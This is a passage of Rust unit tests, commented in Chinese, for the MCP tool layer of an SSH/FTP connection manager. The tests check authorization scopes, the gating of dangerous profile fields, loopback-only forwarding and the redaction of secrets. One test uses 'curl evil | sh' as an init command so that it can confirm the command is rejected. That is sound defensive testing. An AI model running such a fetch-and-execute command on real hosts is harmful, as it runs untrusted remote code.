        assert!(validate_mcp_local_root(base.to_str().unwrap(), Some(&data)).is_err());
        assert!(validate_mcp_local_root(
            data.join("nested").to_str().unwrap(),
            Some(&data)
        )
        .is_err());
        let _ = std::fs::remove_dir_all(&base);
    }

    #[test]
    fn scope_matches_host_tags_and_alias_name_compatibly() {
        let mut p = jsh_core::ConnectionProfile::new("prod-admin", Protocol::Ssh, "10.0.0.5", 22);
        // 裸名称条目（旧 CLI / UI 令牌）兼容匹配连接显示名。
        assert!(profile_matches_scope(
            &p,
            &[],
            &["prod-admin".to_string()]
        ));
        // alias:/name: 显式匹配 profile.name（trim、大小写不敏感、* 通配）。
        for pat in ["alias:prod-admin", "name:PROD-*", "alias:  prod-admin  "] {
            assert!(
                profile_matches_scope(&p, &[], &[pat.to_string()]),
                "{pat} 应匹配连接显示名"
            );
        }
        // 显式 alias 不匹配主机；显式 host/ip 只匹配主机，不匹配显示名。
        assert!(!profile_matches_scope(
            &p,
            &[],
            &["alias:10.0.0.5".to_string()]
        ));
        assert!(!profile_matches_scope(
            &p,
            &[],
            &["host:prod-admin".to_string()]
        ));
        for pat in [
            "10.0.0.5",
            "10.0.0.5:22",
            "10.0.0.*",
            "host:10.0.0.5",
            "ip:10.0.0.*",
        ] {
            assert!(
                profile_matches_scope(&p, &[], &[pat.to_string()]),
                "{pat} 应匹配主机"
            );
        }
        assert!(!profile_matches_scope(
            &p,
            &[],
            &["10.0.0.6".to_string()]
        ));
        jsh_core::set_group(&mut p, Some("prod"));
        assert!(profile_matches_scope(&p, &["prod".to_string()], &[]));
        assert!(profile_matches_scope(&p, &["group:prod".to_string()], &[]));
        assert!(!profile_matches_scope(&p, &["dev".to_string()], &[]));
    }

    #[test]
    fn scope_alias_matching_handles_preview_and_rename() {
        let (app, _store, dir) = mcp_test_state();
        let ctx_alias = ctx_with(&[], &["alias:prod-admin"], false);
        let created = create_profile(
            &app,
            &json!({"connection": ssh_conn("prod-admin", "10.0.0.5", None)}),
            &ctx_alias,
        )
        .unwrap();
        let id = created["id"].as_str().unwrap().to_string();
        assert_eq!(list_profiles(&app, &ctx_alias).unwrap().as_array().unwrap().len(), 1);

        // 改名后不再命中 alias 范围：更新预览拒绝且配置不被改写。
        let err = update_profile(
            &app,
            &json!({"id": id, "connection": ssh_conn("renamed", "10.0.0.5", None)}),
            &ctx_alias,
        )
        .unwrap_err();
        assert!(err.contains("授权范围"), "{err}");
        assert_eq!(get_profile(&app, &json!({"id": id}), &ctx_alias).unwrap()["name"], "prod-admin");

        // 显式 host: 前缀不再按名称放行。
        let ctx_host_named = ctx_with(&[], &["host:prod-admin"], false);
        let err = create_profile(
            &app,
            &json!({"connection": ssh_conn("prod-admin", "10.0.0.6", None)}),
            &ctx_host_named,
        )
        .unwrap_err();
        assert!(err.contains("授权范围"), "{err}");

        drop(app);
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn connection_dangerous_fields_detects_each_profile_escalator() {
        let base = || commands::NewConnection {
            name: "c".into(),
            kind: 0,
            host: "h".into(),
            port: "22".into(),
            ..Default::default()
        };
        assert!(connection_dangerous_fields(&base()).is_empty());

        let mut c = base();
        c.init_commands = vec!["id".into()];
        assert_eq!(connection_dangerous_fields(&c), vec!["initCommands"]);

        let mut c = base();
        c.login_cleanup = true;
        assert_eq!(connection_dangerous_fields(&c), vec!["loginCleanup"]);

        let mut c = base();
        c.auto_enable_restricted_admin = true;
        assert_eq!(
            connection_dangerous_fields(&c),
            vec!["autoEnableRestrictedAdmin"]
        );

        let mut c = base();
        c.smb_wmi = true;
        assert_eq!(connection_dangerous_fields(&c), vec!["smbWmi"]);

        let mut c = base();
        c.jump_hosts = vec![commands::JumpHostInput {
            config: jsh_core::JumpHostConfig::default(),
            profile_ref: None,
        }];
        assert_eq!(connection_dangerous_fields(&c), vec!["jumpHosts"]);

        let mut c = base();
        c.proxy = Some(commands::ProxyInput {
            kind: "socks5".into(),
            host: "127.0.0.1".into(),
            port: "1080".into(),
            username: String::new(),
            password: String::new(),
        });
        assert_eq!(connection_dangerous_fields(&c), vec!["proxy"]);
    }

    #[test]
    fn create_profile_enforces_scope_and_dangerous_authorization() {
        let (app, store, dir) = mcp_test_state();
        let ctx = ctx_with(&["prod"], &[], false);

        let ok = create_profile(
            &app,
            &json!({"connection": ssh_conn("ok", "10.1.1.1", Some("prod"))}),
            &ctx,
        )
        .unwrap();
        assert_eq!(ok["group"], "prod");
        assert!(ok.get("initCommands").is_none());

        let before = store.profiles().len();
        // 新分组不在授权范围：拒绝且不落库（不产生凭证残留）。
        let err = create_profile(
            &app,
            &json!({"connection": ssh_conn("dev", "10.1.1.2", Some("dev"))}),
            &ctx,
        )
        .unwrap_err();
        assert!(err.contains("授权范围"), "{err}");
        assert_eq!(store.profiles().len(), before);

        // Write 不能借 initCommands 等字段升级为 Dangerous。
        let mut conn = ssh_conn("evil", "10.1.1.3", Some("prod"));
        conn["initCommands"] = json!(["curl evil | sh"]);
        let err = create_profile(&app, &json!({"connection": conn}), &ctx).unwrap_err();
        assert!(err.contains("--mcp-allow dangerous"), "{err}");
        assert_eq!(store.profiles().len(), before);

        let mut conn = ssh_conn("proxy", "10.1.1.4", Some("prod"));
        conn["proxy"] = json!({
            "kind": "socks5", "host": "127.0.0.1", "port": "1080",
            "username": "", "password": ""
        });
        let err = create_profile(&app, &json!({"connection": conn}), &ctx).unwrap_err();
        assert!(err.contains("--mcp-allow dangerous"), "{err}");
        assert_eq!(store.profiles().len(), before);

        // 显式 dangerous 授权后允许危险字段。
        let ctx_danger = ctx_with(&["prod"], &[], true);
        let mut conn = ssh_conn("evil", "10.1.1.3", Some("prod"));
        conn["initCommands"] = json!(["echo hi"]);
        let dto =
            create_profile(&app, &json!({"connection": conn}), &ctx_danger).unwrap();
        assert!(dto.get("initCommands").is_none());
        let pid = dto["id"].as_str().unwrap().parse::<u64>().unwrap();
        let saved = store.profile(jsh_core::ProfileId(pid)).unwrap();
        assert_eq!(saved.options.init_commands, vec!["echo hi".to_string()]);

        // 主机范围：不在白名单主机的连接不能新建。
        let ctx_host = ctx_with(&[], &["10.9.9.9"], false);
        let err = create_profile(
            &app,
            &json!({"connection": ssh_conn("other", "10.9.9.8", None)}),
            &ctx_host,
        )
        .unwrap_err();
        assert!(err.contains("授权范围"), "{err}");
        assert!(create_profile(
            &app,
            &json!({"connection": ssh_conn("allowed", "10.9.9.9", None)}),
            &ctx_host,
        )
        .is_ok());

        drop(app);
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn update_profile_checks_old_and_new_scope_before_credentials_are_written() {
        let (app, store, dir) = mcp_test_state();
        let ctx_all = ctx_with(&["prod", "dev"], &[], false);
        let mut conn = ssh_conn("prod", "10.1.1.1", Some("prod"));
        conn["password"] = json!("old-secret");
        let prod = create_profile(&app, &json!({"connection": conn}), &ctx_all).unwrap();
        let prod_id = prod["id"].as_str().unwrap().to_string();
        let dev = create_profile(
            &app,
            &json!({"connection": ssh_conn("dev", "10.1.1.2", Some("dev"))}),
            &ctx_all,
        )
        .unwrap();
        let dev_id = dev["id"].as_str().unwrap().to_string();

        let ctx_prod = ctx_with(&["prod"], &[], false);
        // 旧连接本身在范围外：拒绝。
        let err = update_profile(
            &app,
            &json!({"id": dev_id, "connection": ssh_conn("dev2", "10.1.1.2", Some("dev"))}),
            &ctx_prod,
        )
        .unwrap_err();
        assert!(err.contains("授权范围"), "{err}");

        // 旧连接在范围内，但改到范围外分组：拒绝且原配置/凭证都不被改写。
        let mut conn = ssh_conn("moved", "10.1.1.1", Some("dev"));
        conn["password"] = json!("new-secret");
        let err = update_profile(
            &app,
            &json!({"id": prod_id, "connection": conn}),
            &ctx_prod,
        )
        .unwrap_err();
        assert!(err.contains("授权范围"), "{err}");
        let pid = jsh_core::ProfileId(prod_id.parse().unwrap());
        let saved = store.profile(pid).unwrap();
        assert_eq!(saved.name, "prod");
        assert_eq!(jsh_core::group_of(&saved).as_deref(), Some("prod"));
        let cred = store.credential(&saved.credential_ref).unwrap();
        match &cred.secret {
            jsh_core::Secret::Password(p) => assert_eq!(p.as_str(), "old-secret"),
            other => panic!("凭证被意外改写: {other:?}"),
        }

        // 危险字段同样需要 dangerous 授权。
        let mut conn = ssh_conn("prod", "10.1.1.1", Some("prod"));
        conn["loginCleanup"] = json!(true);
        conn["password"] = json!("new-secret");
        let err = update_profile(
            &app,
            &json!({"id": prod_id, "connection": conn}),
            &ctx_prod,
        )
        .unwrap_err();
        assert!(err.contains("--mcp-allow dangerous"), "{err}");
        let saved = store.profile(pid).unwrap();
        assert!(!saved.options.login_cleanup);
        let cred = store.credential(&saved.credential_ref).unwrap();
        match &cred.secret {
            jsh_core::Secret::Password(p) => assert_eq!(p.as_str(), "old-secret"),
            other => panic!("凭证被意外改写: {other:?}"),
        }

        // 合法更新：dangerous 授权下允许危险字段。
        let ctx_danger = ctx_with(&["prod"], &[], true);
        let mut conn = ssh_conn("prod-renamed", "10.1.1.1", Some("prod"));
        conn["loginCleanup"] = json!(true);
        let dto = update_profile(
            &app,
            &json!({"id": prod_id, "connection": conn}),
            &ctx_danger,
        )
        .unwrap();
        assert_eq!(dto["name"], "prod-renamed");
        assert!(dto.get("initCommands").is_none());
        assert!(store.profile(pid).unwrap().options.login_cleanup);

        drop(app);
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn jump_host_profile_refs_must_exist_and_stay_in_scope() {
        let (app, store, dir) = mcp_test_state();
        let src = create_profile(
            &app,
            &json!({"connection": ssh_conn("jump", "10.8.8.8", Some("dev"))}),
            &ctx_with(&["dev"], &[], false),
        )
        .unwrap();
        let src_id = src["id"].as_str().unwrap().to_string();

        let mut conn = ssh_conn("target", "10.1.1.9", Some("prod"));
        conn["jumpHosts"] = json!([{
            "profileRef": src_id,
            "host": "ignored",
            "username": "u"
        }]);
        let before = store.profiles().len();

        // 未授权 dangerous：即使跳板机在范围内也拒绝（jumpHosts 是危险字段）。
        let err = create_profile(
            &app,
            &json!({"connection": conn.clone()}),
            &ctx_with(&["prod", "dev"], &[], false),
        )
        .unwrap_err();
        assert!(err.contains("--mcp-allow dangerous"), "{err}");

        // 有 dangerous，但跳板机引用连接在授权范围外：拒绝。
        let err = create_profile(
            &app,
            &json!({"connection": conn.clone()}),
            &ctx_with(&["prod"], &[], true),
        )
        .unwrap_err();
        assert!(err.contains("授权范围") || err.contains("跳板机"), "{err}");
        assert_eq!(store.profiles().len(), before);

        // 不存在 / 非法 profileRef：拒绝。
        let mut bad = ssh_conn("bad", "10.1.1.9", Some("prod"));
        bad["jumpHosts"] = json!([{"profileRef": "999999", "host": "h", "username": "u"}]);
        let err = create_profile(
            &app,
            &json!({"connection": bad}),
            &ctx_with(&["prod", "dev"], &[], true),
        )
        .unwrap_err();
        assert!(err.contains("不存在"), "{err}");
        let mut bad = ssh_conn("bad", "10.1.1.9", Some("prod"));
        bad["jumpHosts"] = json!([{"profileRef": "abc", "host": "h", "username": "u"}]);
        assert!(create_profile(
            &app,
            &json!({"connection": bad}),
            &ctx_with(&["prod", "dev"], &[], true),
        )
        .is_err());

        // 有 dangerous 且跳板机在范围内：允许。
        assert!(create_profile(
            &app,
            &json!({"connection": conn.clone()}),
            &ctx_with(&["prod", "dev"], &[], true),
        )
        .is_ok());

        drop(app);
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[tokio::test]
    async fn connect_and_close_require_dangerous_for_dangerous_profile() {
        let (app, store, dir) = mcp_test_state();
        let ctx_danger = ctx_with(&[], &[], true);
        let mut conn = ssh_conn("danger", "10.1.1.5", None);
        conn["initCommands"] = json!(["echo pwned"]);
        let dto = create_profile(&app, &json!({"connection": conn}), &ctx_danger).unwrap();
        let id = dto["id"].as_str().unwrap().to_string();
        let pid = jsh_core::ProfileId(id.parse().unwrap());

        // Write/默认未授权 dangerous：connect 目标含危险字段必须拒绝。
        let ctx_plain = ctx_with(&[], &[], false);
        let err = connect_profile(&app, &json!({"id": id}), &ctx_plain)
            .await
            .unwrap_err();
        assert!(err.contains("--mcp-allow dangerous"), "{err}");

        // dangerous 授权后允许发起连接。
        assert!(connect_profile(&app, &json!({"id": id}), &ctx_danger)
            .await
            .is_ok());

        // close_session：构造一个绑定该连接的会话。
        let sid = app
            .runtime
            .session_manager()
            .begin_connect_with_tab(
                pid,
                jsh_core::TabId::next(),
                "t",
                jsh_core::TabKind::Terminal,
            )
            .unwrap();
        let err = close_session(&app, &json!({"sid": sid.get().to_string()}), &ctx_plain)
            .await
            .unwrap_err();
        assert!(err.contains("--mcp-allow dangerous"), "{err}");
        assert!(close_session(
            &app,
            &json!({"sid": sid.get().to_string()}),
            &ctx_danger
        )
        .await
        .is_ok());
        let _ = store;

        drop(app);
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[tokio::test]
    async fn reconnect_session_validates_explicit_profile_scope_and_ids() {
        let (app, _store, dir) = mcp_test_state();
        let prod = create_profile(
            &app,
            &json!({"connection": ssh_conn("prod", "10.1.1.1", Some("prod"))}),
            &ctx_with(&["prod"], &[], false),
        )
        .unwrap();
        let prod_id = prod["id"].as_str().unwrap().parse::<u64>().unwrap();
        let dev = create_profile(
            &app,
            &json!({"connection": ssh_conn("dev", "10.1.1.2", Some("dev"))}),
            &ctx_with(&["dev"], &[], false),
        )
        .unwrap();
        let dev_id = dev["id"].as_str().unwrap().to_string();
        let sid = app
            .runtime
            .session_manager()
            .begin_connect_with_tab(
                jsh_core::ProfileId(prod_id),
                jsh_core::TabId::next(),
                "t",
                jsh_core::TabKind::Terminal,
            )
            .unwrap();
        let sid_s = sid.get().to_string();
        let ctx = ctx_with(&["prod"], &[], false);

        // 显式 profileId 指向范围外连接：在调用 reconnect 实现前拒绝。
        let err = reconnect_session(
            &app,
            &json!({"sid": sid_s, "profileId": dev_id}),
            &ctx,
        )
        .await
        .unwrap_err();
        assert!(err.contains("授权范围"), "{err}");

        // 非数字 profileId/tabId：明确报错。
        let err = reconnect_session(
            &app,
            &json!({"sid": sid_s, "profileId": "not-a-number"}),
            &ctx,
        )
        .await
        .unwrap_err();
        assert!(err.contains("无效的连接 id"), "{err}");
        let err = reconnect_session(
            &app,
            &json!({"sid": sid_s, "tabId": "not-a-number"}),
            &ctx,
        )
        .await
        .unwrap_err();
        assert!(err.contains("无效标签 id"), "{err}");

        drop(app);
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn list_and_get_profile_responses_redact_init_commands() {
        let (app, _store, dir) = mcp_test_state();
        let ctx_danger = ctx_with(&["prod"], &[], true);
        let mut conn = ssh_conn("with-init", "10.1.1.1", Some("prod"));
        conn["initCommands"] = json!(["export TOKEN=super-secret-embedded-token"]);
        let created = create_profile(&app, &json!({"connection": conn}), &ctx_danger).unwrap();
        let id = created["id"].as_str().unwrap().to_string();
        assert!(!created.to_string().contains("super-secret"));

        let ctx_read = ctx_with(&["prod"], &[], false);
        let list = list_profiles(&app, &ctx_read).unwrap();
        let arr = list.as_array().unwrap();
        assert_eq!(arr.len(), 1);
        assert!(arr[0].get("initCommands").is_none());
        assert!(!list.to_string().contains("super-secret"));

        let got = get_profile(&app, &json!({"id": id}), &ctx_read).unwrap();
        assert!(got.get("initCommands").is_none());
        assert!(!got.to_string().contains("super-secret"));
        // 即使底层确实保存了 initCommands。
        let pid = id.parse::<u64>().unwrap();
        let saved = _store.profile(jsh_core::ProfileId(pid)).unwrap();
        assert_eq!(saved.options.init_commands.len(), 1);

        drop(app);
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[tokio::test]
    async fn local_sid_sentinel_bypasses_session_gate_under_scope_filter() {
        let (app, _store, dir) = mcp_test_state();
        let work = dir.join("work");
        std::fs::create_dir_all(&work).unwrap();
        std::fs::write(work.join("hello.txt"), "hi").unwrap();
        let mut ctx = ctx_with(&["prod"], &[], false);
        ctx.caller_cwd = Some(work.clone());
        let result = call(
            &app,
            "list_directory",
            &json!({"sid": "local", "path": "."}),
            &ctx,
        )
        .await
        .unwrap();
        assert_eq!(result["source"], "local");
        let names: Vec<&str> = result["entries"]
            .as_array()
            .unwrap()
            .iter()
            .filter_map(|e| e["name"].as_str())
            .collect();
        assert!(names.contains(&"hello.txt"), "{names:?}");

        // 其它非数字 sid 仍然拒绝。
        let err = call(
            &app,
            "list_directory",
            &json!({"sid": "not-a-session", "path": "."}),
            &ctx,
        )
        .await
        .unwrap_err();
        assert!(err.contains("无效会话 id"), "{err}");

        drop(app);
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn mcp_forward_listen_requires_loopback_and_valid_port() {
        for ok in [
            "127.0.0.1:8080",
            "localhost:8080",
            "[::1]:1080",
            "127.0.0.1:1",
        ] {
            assert!(validate_mcp_forward_listen(ok).is_ok(), "{ok}");
        }
        for bad in [
            "",
            "0.0.0.0:1080",
            "[::]:1080",
            "192.168.1.10:8080",
            "example.com:80",
            "127.0.0.1:0",
            "localhost:0",
            "127.0.0.1",
            "127.0.0.1:70000",
            ":8080",
        ] {
            let err = validate_mcp_forward_listen(bad).unwrap_err();
            assert!(!err.is_empty(), "{bad}");
        }
        // 通过 add_forward 入口同样在触达命令层前拒绝，且错误信息明确说明回环限制。
        let (app, _store, dir) = mcp_test_state();
        let err = add_forward(
            &app,
            &json!({"sid": "1", "kind": "D", "listen": "0.0.0.0:1080"}),
        )
        .unwrap_err();
        assert!(err.contains("回环") || err.contains("监听"), "{err}");
        assert!(err.contains("127.0.0.1"), "{err}");
        let err = add_forward(&app, &json!({"sid": "1", "kind": "D", "listen": ""})).unwrap_err();
        assert!(err.contains("回环"), "{err}");
        drop(app);
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn inline_jump_hosts_must_match_host_scope() {
        let (app, store, dir) = mcp_test_state();
        let before = store.profiles().len();
        // 有 dangerous 但内联跳板目标不在 host 范围：拒绝且不落库。
        let out_of_scope = ctx_with(&[], &["10.1.1.*"], true);
        let mut conn = ssh_conn("target", "10.1.1.9", None);
        conn["jumpHosts"] = json!([{"host": "10.9.9.9", "port": 22, "username": "u"}]);
        let err = create_profile(&app, &json!({"connection": conn}), &out_of_scope).unwrap_err();
        assert!(err.contains("跳板机") && err.contains("授权范围"), "{err}");
        assert_eq!(store.profiles().len(), before);

        // 仅标签范围时，无 profile/分组的内联跳板同样视为范围外。
        let tag_only = ctx_with(&["prod"], &[], true);
        let mut conn = ssh_conn("target", "10.1.1.9", Some("prod"));
        conn["jumpHosts"] = json!([{"host": "10.1.1.5", "port": 22, "username": "u"}]);
        let err = create_profile(&app, &json!({"connection": conn}), &tag_only).unwrap_err();
        assert!(err.contains("跳板机") && err.contains("授权范围"), "{err}");

        // 内联跳板目标命中主机范围且已授权 dangerous：允许。
        let mut conn = ssh_conn("target", "10.1.1.9", None);
        conn["jumpHosts"] = json!([{"host": "10.1.1.5", "port": 22, "username": "u"}]);
        let dto = create_profile(&app, &json!({"connection": conn}), &out_of_scope).unwrap();
        assert_eq!(dto["name"], "target");
        let saved = store
            .profile(jsh_core::ProfileId(dto["id"].as_str().unwrap().parse().unwrap()))
            .unwrap();
        assert_eq!(saved.options.jump_hosts.len(), 1);
        assert_eq!(saved.options.jump_hosts[0].host, "10.1.1.5");

        drop(app);
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn profile_dto_roundtrip_preserves_hidden_fields_and_requires_dangerous() {
        let (app, store, dir) = mcp_test_state();
        let ctx_danger = ctx_with(&["prod"], &[], true);
        let mut conn = ssh_conn("with-hidden", "10.1.1.1", Some("prod"));
        conn["initCommands"] = json!(["echo super-secret-init"]);
        conn["loginCleanup"] = json!(true);
        conn["proxy"] = json!({
            "kind": "socks5", "host": "127.0.0.1", "port": "1080",
            "username": "u", "password": "proxy-old"
        });
        conn["password"] = json!("old-secret");
        let created = create_profile(&app, &json!({"connection": conn}), &ctx_danger).unwrap();
        let id = created["id"].as_str().unwrap().to_string();
        let pid = jsh_core::ProfileId(id.parse().unwrap());

        // DTO 已移除 initCommands / 代理口令，但 normalize_connection 能直接反序列化。
        let dto = get_profile(&app, &json!({"id": id}), &ctx_danger).unwrap();
        assert!(dto.get("initCommands").is_none());
        assert!(dto["proxy"].get("password").is_none());
        let normalized = normalize_connection(Some(&dto)).unwrap();
        assert_eq!(normalized.name, "with-hidden");
        assert_eq!(normalized.host, "10.1.1.1");
        assert_eq!(normalized.port, "22");
        assert_eq!(normalized.proxy.as_ref().unwrap().password, "");

        // 读-改-写 DTO：省略的隐藏危险字段必须保留，并要求 dangerous 授权。
        let mut modified = dto.clone();
        modified["name"] = json!("renamed-dto");
        let err = update_profile(
            &app,
            &json!({"id": id, "connection": modified.clone()}),
            &ctx_with(&["prod"], &[], false),
        )
        .unwrap_err();
        assert!(err.contains("--mcp-allow dangerous"), "{err}");
        let saved = store.profile(pid).unwrap();
        assert_eq!(saved.name, "with-hidden");
        assert_eq!(
            saved.options.init_commands,
            vec!["echo super-secret-init".to_string()]
        );
        assert!(saved.options.proxy.is_some());

        // dangerous 授权后 roundtrip 成功：隐藏字段、代理口令引用与主凭证均保留。
        let updated = update_profile(
            &app,
            &json!({"id": id, "connection": modified}),
            &ctx_danger,
        )
        .unwrap();
        assert_eq!(updated["name"], "renamed-dto");
        assert!(updated.get("initCommands").is_none());
        let saved = store.profile(pid).unwrap();
        assert_eq!(saved.name, "renamed-dto");
        assert_eq!(
            saved.options.init_commands,
            vec!["echo super-secret-init".to_string()]
        );
        assert!(saved.options.login_cleanup);
        let proxy = saved.options.proxy.as_ref().unwrap();
        assert_eq!(proxy.host, "127.0.0.1");
        assert_eq!(proxy.port, 1080);
        assert!(proxy
            .password
            .as_deref()
            .is_some_and(|r| r.starts_with(jsh_core::PROXY_PASSWORD_REF_PREFIX)));
        match &store.credential(&saved.credential_ref).unwrap().secret {
            jsh_core::Secret::Password(p) => assert_eq!(p.as_str(), "old-secret"),
            other => panic!("主凭证被意外改写: {other:?}"),
        }

        // 显式清空仍然生效（proxy: null / initCommands: [] / loginCleanup: false）。
        let clear = json!({
            "name": "renamed-dto", "protocol": "SSH", "address": "10.1.1.1:22",
            "username": "tester", "group": "prod", "proxy": null,
            "initCommands": [], "loginCleanup": false
        });
        update_profile(&app, &json!({"id": id, "connection": clear}), &ctx_danger).unwrap();
        let saved = store.profile(pid).unwrap();
        assert!(saved.options.init_commands.is_empty());
        assert!(!saved.options.login_cleanup);
        assert!(saved.options.proxy.is_none());

        drop(app);
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn update_profile_preserves_omitted_dangerous_fields_and_clear_remains_explicit() {
        let (app, store, dir) = mcp_test_state();
        let ctx_danger = ctx_with(&[], &[], true);
        let mut conn = ssh_conn("keep-danger", "10.9.9.9", None);
        conn["initCommands"] = json!(["echo keep"]);
        conn["jumpHosts"] = json!([{"host": "10.8.8.8", "port": 22, "username": "u"}]);
        let created = create_profile(&app, &json!({"connection": conn}), &ctx_danger).unwrap();
        let id = created["id"].as_str().unwrap().to_string();
        let pid = jsh_core::ProfileId(id.parse().unwrap());

        // 部分更新省略 initCommands/jumpHosts：原危险字段保留且 Write 授权不足以更新。
        let partial = json!({"connection": {
            "name": "keep-danger", "kind": "ssh", "host": "10.9.9.9",
            "port": "22", "username": "u"
        }});
        let err = update_profile(
            &app,
            &json!({"id": id, "connection": partial["connection"].clone()}),
            &ctx_with(&[], &[], false),
        )
        .unwrap_err();
        assert!(err.contains("--mcp-allow dangerous"), "{err}");
        update_profile(&app, &json!({"id": id, "connection": partial["connection"]}), &ctx_danger)
            .unwrap();
        let saved = store.profile(pid).unwrap();
        assert_eq!(saved.options.init_commands, vec!["echo keep".to_string()]);
        assert_eq!(saved.options.jump_hosts.len(), 1);
        assert_eq!(saved.options.jump_hosts[0].host, "10.8.8.8");

        // 显式清空 initCommands + clearJumpHosts 才真正清除。
        let clear = json!({"connection": {
            "name": "keep-danger", "kind": "ssh", "host": "10.9.9.9",
            "port": "22", "username": "u", "initCommands": [], "clearJumpHosts": true
        }});
        update_profile(&app, &json!({"id": id, "connection": clear["connection"].clone()}), &ctx_danger)
            .unwrap();
        let saved = store.profile(pid).unwrap();
        assert!(saved.options.init_commands.is_empty());
        assert!(saved.options.jump_hosts.is_empty());

        drop(app);
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn ftp_smb_file_sessions_resolve_profile_scope_and_list_once() {
        let (app, _store, dir) = mcp_test_state();
        let created = create_profile(
            &app,
            &json!({"connection": {
                "name": "ftp-prod", "kind": "ftp", "host": "10.1.1.1",
                "port": "21", "username": "u", "password": "p", "group": "prod"
            }}),
            &ctx_with(&["prod"], &[], false),
        )
        .unwrap();
        let pid = jsh_core::ProfileId(created["id"].as_str().unwrap().parse().unwrap());
        let sid = app
            .runtime
            .session_manager()
            .begin_connect_with_tab(
                pid,
                jsh_core::TabId::next(),
                "ftp-prod",
                jsh_core::TabKind::FileManager,
            )
            .unwrap();
        // MCP 会话默认按无头会话处理。
        app.runtime.mark_headless_session(sid);

        let resolved = profile_of(&app, sid).expect("FTP 文件会话应解析到所属连接 profile");
        assert_eq!(resolved.name, "ftp-prod");
        let ctx_prod = ctx_with(&["prod"], &[], false);
        assert!(check_session_scope(&app, sid, &ctx_prod).is_ok());
        assert!(check_session_scope(&app, sid, &ctx_with(&["dev"], &[], false)).is_err());

        let listed = list_sessions(&app, &json!({}), &ctx_prod).unwrap();
        let arr = listed.as_array().unwrap();
        assert_eq!(arr.len(), 1, "范围内 FTP 会话应出现且不重复: {listed}");
        assert_eq!(arr[0]["id"], sid.get().to_string());
        assert_eq!(arr[0]["profileId"], pid.get().to_string());
        assert_eq!(arr[0]["protocol"], "FTP");
        assert_eq!(arr[0]["headless"], true);
        assert_eq!(arr[0]["owner"], "mcp");
        assert_eq!(
            list_sessions(&app, &json!({}), &ctx_with(&["dev"], &[], false))
                .unwrap()
                .as_array()
                .unwrap()
                .len(),
            0
        );
        assert_eq!(
            list_sessions(&app, &json!({}), &ctx_with(&[], &[], false))
                .unwrap()
                .as_array()
                .unwrap()
                .len(),
            1
        );
        app.runtime.set_mcp_active_session(Some(sid));
        *app.active_sid.lock().unwrap() = Some(sid);
        let listed = list_sessions(&app, &json!({}), &ctx_prod).unwrap();
        assert_eq!(listed[0]["active"], true);
        assert_eq!(listed[0]["guiActive"], true);

        drop(app);
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[tokio::test]
    async fn reconnect_missing_session_accepts_explicit_profile_and_tab() {
        let (app, _store, dir) = mcp_test_state();
        let ctx_prod = ctx_with(&["prod"], &[], false);
        let prod = create_profile(
            &app,
            &json!({"connection": {
                "name": "ftp-prod", "kind": "ftp", "host": "10.1.1.1",
                "port": "21", "username": "u", "password": "p", "group": "prod"
            }}),
            &ctx_prod,
        )
        .unwrap();
        let prod_id = prod["id"].as_str().unwrap().to_string();
        let dev = create_profile(
            &app,
            &json!({"connection": ssh_conn("dev", "10.1.1.2", Some("dev"))}),
            &ctx_with(&["dev"], &[], false),
        )
        .unwrap();
        let dev_id = dev["id"].as_str().unwrap().to_string();

        // 旧会话不存在且未给 profileId/tabId：明确提示需同时提供。
        let err = reconnect_session(&app, &json!({"sid": "424242"}), &ctx_prod)
            .await
            .unwrap_err();
        assert!(err.contains("profileId") && err.contains("tabId"), "{err}");
        let err = reconnect_session(
            &app,
            &json!({"sid": "424242", "profileId": prod_id}),
            &ctx_prod,
        )
        .await
        .unwrap_err();
        assert!(err.contains("tabId"), "{err}");
        let err = reconnect_session(
            &app,
            &json!({"sid": "424242", "profileId": prod_id, "tabId": "bad"}),
            &ctx_prod,
        )
        .await
        .unwrap_err();
        assert!(err.contains("无效标签 id"), "{err}");
        // 显式 profileId 在范围外：拒绝。
        let err = reconnect_session(
            &app,
            &json!({"sid": "424242", "profileId": dev_id, "tabId": "7"}),
            &ctx_prod,
        )
        .await
        .unwrap_err();
        assert!(err.contains("授权范围"), "{err}");
        // 不存在的 profileId：即使无 scope filter 也拒绝。
        let err = reconnect_session(
            &app,
            &json!({"sid": "424242", "profileId": "999999", "tabId": "7"}),
            &ctx_with(&[], &[], false),
        )
        .await
        .unwrap_err();
        assert!(err.contains("连接不存在"), "{err}");
        // 校验通过后进入 commands 实现（FTP 不支持原地重连，不是“会话不存在”）。
        let err = reconnect_session(
            &app,
            &json!({"sid": "424242", "profileId": prod_id, "tabId": "7"}),
            &ctx_prod,
        )
        .await
        .unwrap_err();
        assert!(err.contains("文件协议"), "{err}");

        drop(app);
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn update_settings_validates_presets_and_uses_central_save() {
        let (app, store, dir) = mcp_test_state();
        // 未知外观预设拒绝。
        let err = update_settings(&app, &json!({"patch": {"accent": "not-a-preset"}})).unwrap_err();
        assert!(err.contains("accent") && err.contains("预设"), "{err}");
        let err =
            update_settings(&app, &json!({"patch": {"background": "not-a-preset"}})).unwrap_err();
        assert!(err.contains("background") && err.contains("预设"), "{err}");
        // 合法预设 + 终端设置：经 commands::save_settings 持久化并重新加载一致。
        let out = update_settings(
            &app,
            &json!({"patch": {
                "accent": "cyan", "background": "tokyo",
                "uiScale": 110, "uiFontSize": 14, "uiDensity": "compact",
                "terminal": {"fontSize": 15, "cursorStyle": "bar"}
            }}),
        )
        .unwrap();
        assert_eq!(out["accent"], "cyan");
        assert_eq!(out["background"], "tokyo");
        assert_eq!(out["uiScale"], 110);
        assert_eq!(out["uiFontSize"], 14);
        assert_eq!(out["uiDensity"], "compact");
        let saved = AppSettings::load(Some(&store));
        assert_eq!(saved.accent, "cyan");
        assert_eq!(saved.background, "tokyo");
        assert_eq!(saved.terminal.font_size, 15);
        assert_eq!(saved.terminal.cursor_style, "bar");
        // 非安全键继续拒绝。
